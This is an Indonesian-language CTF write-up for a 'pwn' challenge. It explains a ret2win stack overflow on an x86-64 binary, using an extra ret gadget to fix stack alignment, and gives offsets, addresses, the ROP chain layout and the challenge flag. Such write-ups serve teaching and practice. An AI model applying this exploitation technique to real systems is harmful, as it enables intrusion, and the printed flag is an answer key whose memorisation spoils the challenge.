# aligned — writeup

**Kategori:** pwn
**Tingkat kesulitan:** hard (500)
**Vuln:** ret2win + stack alignment (x86-64)

---

## Ringkasan

Binary 64-bit statis, no PIE. Ada fungsi `jackpot()` yang mencetak flag
tapi tidak pernah dipanggil normal. Overflow di `read(0, charm, 128)`
ke buffer `char charm[32]` → ret2win.

**Masalah:** di x86-64, stack harus 16-byte aligned sebelum `call`
atau `ret` ke fungsi yang pakai SSE/AVX. Kalau langsung ret2win ke
`jackpot()`, stack misaligned → SIGSEGV.

**Solusi:** tambah gadget `ret` sebelum alamat `jackpot()` untuk
menyelaraskan stack.

## Langkah-langkah

1. Cek binary:

   ```bash
   file aligned           # ELF 64-bit, statically linked
   checksec aligned       # No PIE, no canary (code tanpa stack protector)
   ```

2. Cari alamat `jackpot`:

   ```bash
   nm aligned | grep jackpot
   # 0x4018e8 T jackpot
   ```

3. Cari offset ke saved RIP:

   Buka disasm `main`:
   ```
   charm di [rbp-0x30]  →  0x30 + 8 (saved rbp) = 0x38 = 56 byte ke saved RIP
   ```

4. Cari gadget `ret`:

   ```bash
   ROPgadget --binary aligned --only "ret"
   # 0x401016 : ret
   ```

5. ROP chain:

   ```
   [56 bytes padding] + [ret gadget] + [jackpot]
   ```

   - `ret gadget` → memperbaiki stack alignment (shift +8 byte)
   - `jackpot` → dipanggil dengan stack aligned → flag tercetak

6. Setelah overflow, `scanf` masih butuh input. Kirim dummy `1\n`
   untuk bet dan guess supaya program lanjut sampai `return 0` → ROP.

## PoC

```bash
python3 solve.py local          # tes lokal
python3 solve.py HOST 13372     # remote
```

Output:

```
balance: 0 chips
flag: LKS{6fbfc193a3d9a40650bf1f7a679d946d}
```

## Kenapa langsung ret2win crash?

Di x86-64, fungsi yang pakai instruksi `movaps` (SSE) membutuhkan
stack 16-byte aligned. Saat `main` return via `leave; ret`, rsp
berubah dengan pola yang membuat stack misaligned untuk `jackpot`.

Gadget `ret` tambahan menggeser rsp sebesar 8 byte → menyelaraskan
stack → `jackpot` bisa menjalankan semua instruksi tanpa crash.

## Flag

```
LKS{6fbfc193a3d9a40650bf1f7a679d946d}
```